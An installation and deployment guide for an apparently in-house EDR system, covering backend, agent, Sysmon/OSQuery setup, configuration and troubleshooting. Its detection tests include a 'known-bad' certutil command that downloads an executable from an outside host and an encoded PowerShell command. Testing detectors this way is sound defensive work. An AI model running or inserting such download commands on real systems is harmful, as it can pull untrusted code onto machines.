# EDR System Installation & Deployment Guide

## Table of Contents

1. [Prerequisites](#prerequisites)
2. [Backend Server Installation](#backend-server-installation)
3. [Agent Installation](#agent-installation)
4. [Configuration](#configuration)
5. [Verification](#verification)
6. [Troubleshooting](#troubleshooting)

---

## Prerequisites

### System Requirements

**Backend Server**:
- OS: Windows Server 2019+ or Linux (Ubuntu 20.04+, CentOS 8+)
- CPU: 8+ cores (16+ recommended for production)
- RAM: 16GB minimum (64GB+ recommended for production)
- Storage: 500GB+ SSD (1TB+ for production)
- Network: 1 Gbps

**Endpoint Agent**:
- OS: Windows 10 1909+ or Windows Server 2016+
- CPU: 2+ cores
- RAM: 4GB minimum
- Storage: 10GB free space
- Network: Connectivity to backend server on port 8443

### Software Prerequisites

**Backend**:
- Python 3.10 or higher
- Elasticsearch 8.x
- Redis 5.x+
- Git (for deployment)

**Agent**:
- Python 3.10 or higher
- PowerShell 5.1+
- .NET Framework 4.7.2+

### Download Components

1. **Sysmon**: https://live.sysinternals.com/Sysmon64.exe
2. **OSQuery**: https://osquery.io/downloads
3. **Python**: https://www.python.org/downloads/

---

## Backend Server Installation

### Step 1: Install Elasticsearch

**Windows**:
```powershell
# Download and install Elasticsearch
Invoke-WebRequest -Uri https://artifacts.elastic.co/downloads/elasticsearch/elasticsearch-8.11.0-windows-x86_64.zip -OutFile elasticsearch.zip
Expand-Archive -Path elasticsearch.zip -DestinationPath C:\elasticsearch
cd C:\elasticsearch\elasticsearch-8.11.0

# Install as service
.\bin\elasticsearch-service.bat install

# Configure
# Edit config\elasticsearch.yml:
#   cluster.name: edr-cluster
#   network.host: 0.0.0.0
#   xpack.security.enabled: true

# Start service
.\bin\elasticsearch-service.bat start
```

**Linux**:
```bash
# Download and install
wget https://artifacts.elastic.co/downloads/elasticsearch/elasticsearch-8.11.0-linux-x86_64.tar.gz
tar -xzf elasticsearch-8.11.0-linux-x86_64.tar.gz
cd elasticsearch-8.11.0

# Configure
vim config/elasticsearch.yml
# Set cluster.name: edr-cluster
# Set network.host: 0.0.0.0

# Start
./bin/elasticsearch -d
```

### Step 2: Install Redis

**Windows**:
```powershell
# Download Redis for Windows
# From: https://github.com/microsoftarchive/redis/releases
# Install and start service
```

**Linux**:
```bash
sudo apt-get install redis-server
sudo systemctl start redis
sudo systemctl enable redis
```

### Step 3: Install EDR Backend

```powershell
# Clone or copy EDR repository
cd C:\EDR

# Install Python dependencies
cd backend
python -m pip install -r requirements.txt

# Configure
# Edit config\server_config.yaml
#   - Set Elasticsearch connection details
#   - Set Redis connection
#   - Configure authentication keys

# Generate SSL certificates (for production use proper CA)
# For testing, use self-signed:
openssl req -x509 -newkey rsa:4096 -keyout certs\server.key -out certs\server.crt -days 365 -nodes

# Start backend server
python server.py
```

**Verify Backend**:
```powershell
# Check health endpoint
Invoke-RestMethod -Uri https://localhost:8443/api/v1/health -SkipCertificateCheck
```

---

## Agent Installation

### Automated Installation (Recommended)

```powershell
# Run deployment script
cd C:\EDR\scripts
.\deploy.ps1 -Component Agent -ServerUrl "https://edr.corp.local:8443" -ApiKey "your-api-key-here"
```

### Manual Installation

#### Step 1: Install Sysmon

```powershell
# Download Sysmon
Invoke-WebRequest -Uri https://live.sysinternals.com/Sysmon64.exe -OutFile Sysmon64.exe

# Install with EDR configuration
.\Sysmon64.exe -accepteula -i ..\config\sysmon-config.xml

# Verify installation
Get-Service Sysmon64
```

#### Step 2: Install OSQuery

```powershell
# Download OSQuery MSI
Invoke-WebRequest -Uri https://pkg.osquery.io/windows/osquery-5.10.2.msi -OutFile osquery.msi

# Install silently
msiexec /i osquery.msi /quiet /norestart

# Verify installation
& "C:\Program Files\osquery\osqueryi.exe" --version
```

#### Step 3: Install EDR Agent

```powershell
# Navigate to agent directory
cd C:\EDR\agent

# Install Python dependencies
python -m pip install -r requirements.txt

# Configure agent
# Edit config\agent_config.yaml
#   - Set server URL
#   - Set API key
#   - Adjust collection settings if needed

# Test agent manually
python main.py

# If successful, install as service
# Using NSSM (Non-Sucking Service Manager):
nssm install EDRAgent "C:\Python310\python.exe" "C:\EDR\agent\main.py"
nssm set EDRAgent AppDirectory "C:\EDR\agent"
nssm set EDRAgent DisplayName "EDR Agent"
nssm set EDRAgent Description "Endpoint Detection and Response Agent"
nssm set EDRAgent Start SERVICE_AUTO_START

# Start service
nssm start EDRAgent

# Verify service
Get-Service EDRAgent
```

---

## Configuration

### Agent Configuration

**File**: `agent\config\agent_config.yaml`

**Key Settings**:
```yaml
# Backend connection
server:
  url: "https://edr-server.corp.local:8443"
  api_key: "your-secure-api-key"
  verify_tls: true

# Collection settings
collection:
  sysmon:
    enabled: true
    poll_interval: 5  # seconds
  
  osquery:
    enabled: true
    query_interval: 300  # seconds

# Detection
detection:
  enabled: true
  real_time: true

# Response
response:
  enabled: true
  allowed_actions:
    - "kill_process"
    - "isolate_network"
    - "quarantine_file"

# Performance
performance:
  max_cpu_percent: 5
  max_memory_mb: 150
```

### Backend Configuration

**File**: `backend\config\server_config.yaml`

**Key Settings**:
```yaml
# Server
server:
  host: "0.0.0.0"
  port: 8443
  ssl_enabled: true
  ssl_cert: "certs/server.crt"
  ssl_key: "certs/server.key"

# Elasticsearch
elasticsearch:
  hosts:
    - "https://localhost:9200"
  username: "elastic"
  password: "your-elastic-password"
  
# Authentication
authentication:
  secret_key: "generate-secure-random-key"
  api_keys:
    - key: "agent-key-production"
      permissions: ["agent"]

# Detection
detection:
  enabled: true
  rules_path: "../detection-rules"

# Response
response:
  enabled: true
  require_authorization: true
```

### Sysmon Configuration

**File**: `config\sysmon-config.xml`

**Customization**:
```xml
<!-- Adjust filtering to reduce noise -->
<EventFiltering>
  <!-- Exclude noisy processes -->
  <RuleGroup name="" groupRelation="or">
    <ProcessCreate onmatch="exclude">
      <Image condition="is">C:\Windows\System32\svchost.exe</Image>
    </ProcessCreate>
  </RuleGroup>
</EventFiltering>
```

Update configuration:
```powershell
Sysmon64.exe -c config\sysmon-config.xml
```

---

## Verification

### Agent Verification

**Check Service Status**:
```powershell
Get-Service EDRAgent
# Status should be "Running"
```

**Check Agent Logs**:
```powershell
Get-Content C:\ProgramData\EDR\logs\agent.log -Tail 50
```

**Expected Log Output**:
```
2026-01-18 10:15:23 - EDRAgent - INFO - EDR Agent Starting...
2026-01-18 10:15:23 - EDRAgent - INFO - ✓ Secure transport initialized
2026-01-18 10:15:23 - EDRAgent - INFO - ✓ Telemetry collector initialized
2026-01-18 10:15:23 - EDRAgent - INFO - ✓ Sysmon integration initialized
2026-01-18 10:15:23 - EDRAgent - INFO - ✓ OSQuery integration initialized
2026-01-18 10:15:23 - EDRAgent - INFO - EDR Agent is now RUNNING
```

**Test Detection**:
```powershell
# Run test command that should trigger alert
powershell.exe -EncodedCommand "VwByAGkAdABlAC0ASABvAHMAdAAgACIAVABlAHMAdAAiAA=="

# Check for alert in backend
# Should trigger "PowerShell Encoded Command Execution" rule
```

### Backend Verification

**Check Health Endpoint**:
```powershell
Invoke-RestMethod -Uri https://edr-server.corp.local:8443/api/v1/health -Headers @{"Authorization"="Bearer your-api-key"}
```

**Expected Response**:
```json
{
  "status": "healthy",
  "elasticsearch": "connected",
  "detection_engine": "running",
  "version": "1.0.0"
}
```

**Check Metrics**:
```powershell
Invoke-RestMethod -Uri https://edr-server.corp.local:8443/api/v1/metrics -Headers @{"Authorization"="Bearer your-api-key"}
```

**Query Events**:
```powershell
$body = @{
    hostname = "WORKSTATION01"
    limit = 10
} | ConvertTo-Json

Invoke-RestMethod -Method POST -Uri https://edr-server.corp.local:8443/api/v1/events/query `
    -Headers @{"Authorization"="Bearer your-api-key"; "Content-Type"="application/json"} `
    -Body $body
```

---

## Troubleshooting

### Agent Not Starting

**Symptom**: EDRAgent service won't start

**Checks**:
1. Verify Python installation:
   ```powershell
   python --version
   # Should be 3.10+
   ```

2. Check dependencies:
   ```powershell
   cd C:\EDR\agent
   python -m pip install -r requirements.txt
   ```

3. Test manually:
   ```powershell
   python main.py
   # Review error output
   ```

4. Check permissions:
   ```powershell
   # Service must run as SYSTEM
   # Verify file permissions allow SYSTEM access
   ```

### No Telemetry Received

**Symptom**: Backend not receiving events from agent

**Checks**:
1. Network connectivity:
   ```powershell
   Test-NetConnection -ComputerName edr-server.corp.local -Port 8443
   ```

2. Check agent logs:
   ```powershell
   Get-Content C:\ProgramData\EDR\logs\agent.log -Tail 100 | Select-String "error"
   ```

3. Verify API key:
   ```powershell
   # Check agent config has correct API key
   Get-Content C:\EDR\agent\config\agent_config.yaml | Select-String "api_key"
   ```

4. Check Sysmon events:
   ```powershell
   Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 10
   ```

### High CPU Usage

**Symptom**: Agent consuming excessive CPU

**Checks**:
1. Check Sysmon configuration:
   ```powershell
   # Review filtering rules to reduce noise
   # Exclude known noisy processes
   ```

2. Adjust collection intervals:
   ```yaml
   # In agent_config.yaml
   collection:
     sysmon:
       poll_interval: 10  # Increase from 5
     osquery:
       query_interval: 600  # Increase from 300
   ```

3. Review detection rules:
   ```yaml
   # Disable complex rules if needed
   detection:
     enabled: false  # Temporarily disable
   ```

### Elasticsearch Connection Failed

**Symptom**: Backend can't connect to Elasticsearch

**Checks**:
1. Verify Elasticsearch is running:
   ```powershell
   # Windows
   Get-Service Elasticsearch

   # Linux
   systemctl status elasticsearch
   ```

2. Test connection:
   ```powershell
   Invoke-RestMethod -Uri https://localhost:9200 -Credential (Get-Credential)
   ```

3. Check credentials in config:
   ```yaml
   # In server_config.yaml
   elasticsearch:
     username: "elastic"
     password: "correct-password"
   ```

4. Review Elasticsearch logs:
   ```powershell
   # Windows
   Get-Content C:\elasticsearch\logs\edr-cluster.log -Tail 50
   ```

### Alerts Not Generated

**Symptom**: No alerts appearing despite suspicious activity

**Checks**:
1. Verify detection engine running:
   ```powershell
   # Check backend logs
   Get-Content backend\logs\server.log | Select-String "DetectionEngine"
   ```

2. Test detection rule manually:
   ```powershell
   # Run known-bad command
   certutil.exe -urlcache -split -f http://test.com/file.exe
   # Should trigger "LOLBin - Certutil Download" rule
   ```

3. Check rule configuration:
   ```yaml
   # In detection_rules.yaml
   rules:
     - id: "CMD-003"
       enabled: true  # Ensure enabled
   ```

4. Review confidence thresholds:
   ```yaml
   # Check if alerts being filtered by threshold
   ```

---

## Production Deployment Checklist

### Security Hardening

- [ ] Use CA-signed certificates (not self-signed)
- [ ] Enable certificate pinning in agent
- [ ] Implement MFA for analyst accounts
- [ ] Configure firewall rules (allow only 8443)
- [ ] Enable Elasticsearch security features
- [ ] Rotate API keys regularly (90 days)
- [ ] Implement network segmentation
- [ ] Enable audit logging
- [ ] Deploy behind WAF/DDoS protection

### Performance Tuning

- [ ] Adjust Sysmon filtering for environment
- [ ] Optimize OSQuery query intervals
- [ ] Configure Elasticsearch index lifecycle
- [ ] Implement log rotation
- [ ] Set up monitoring (Prometheus/Grafana)
- [ ] Configure resource quotas
- [ ] Test at scale (load testing)

### Operational Readiness

- [ ] Train SOC analysts on platform
- [ ] Define incident response procedures
- [ ] Establish on-call rotation
- [ ] Configure alerting thresholds
- [ ] Create runbooks for common scenarios
- [ ] Set up backup and recovery
- [ ] Document escalation paths
- [ ] Schedule regular rule tuning
- [ ] Plan for updates and maintenance

### Compliance

- [ ] Document data retention policies
- [ ] Implement PII redaction (if needed)
- [ ] Configure audit logging
- [ ] Review with legal/compliance team
- [ ] Obtain necessary approvals
- [ ] Create privacy impact assessment

---

## Support & Maintenance

### Log Locations

**Agent**:
- Logs: `C:\ProgramData\EDR\logs\agent.log`
- Buffer: `C:\ProgramData\EDR\buffer\`
- Quarantine: `C:\ProgramData\EDR\Quarantine\`

**Backend**:
- Logs: `backend\logs\server.log`
- Configuration: `backend\config\server_config.yaml`

**Sysmon**:
- Event Log: `Microsoft-Windows-Sysmon/Operational`
- Configuration: `HKLM\SYSTEM\CurrentControlSet\Services\SysmonDrv\Parameters`

### Common Tasks

**Update Detection Rules**:
```powershell
# Edit rules
vim backend\detection-rules\<rule-file>.yaml

# Rules updated automatically (5 minute interval)
# Or restart backend for immediate update
```

**View Agent Metrics**:
```powershell
# Check via API
Invoke-RestMethod -Uri https://edr-server.corp.local:8443/api/v1/agents/<agent-id>/status
```

**Isolate Endpoint**:
```powershell
# Via API
Invoke-RestMethod -Method POST -Uri https://edr-server.corp.local:8443/api/v1/isolate/<agent-id> `
    -Headers @{"Authorization"="Bearer $apiKey"} `
    -Body '{"reason":"Suspicious activity detected"}'
```

**Backup Configuration**:
```powershell
# Backup Elasticsearch indices
# Backup configuration files
# Backup detection rules
```

---

## Additional Resources

- **Architecture Documentation**: `docs\architecture.md`
- **Response Playbooks**: `docs\response_playbooks.md`
- **Threat Model**: `docs\threat_model.md`
- **API Documentation**: https://edr-server.corp.local:8443/docs
- **MITRE ATT&CK**: https://attack.mitre.org/

---

**Version**: 1.0  
**Last Updated**: January 2026
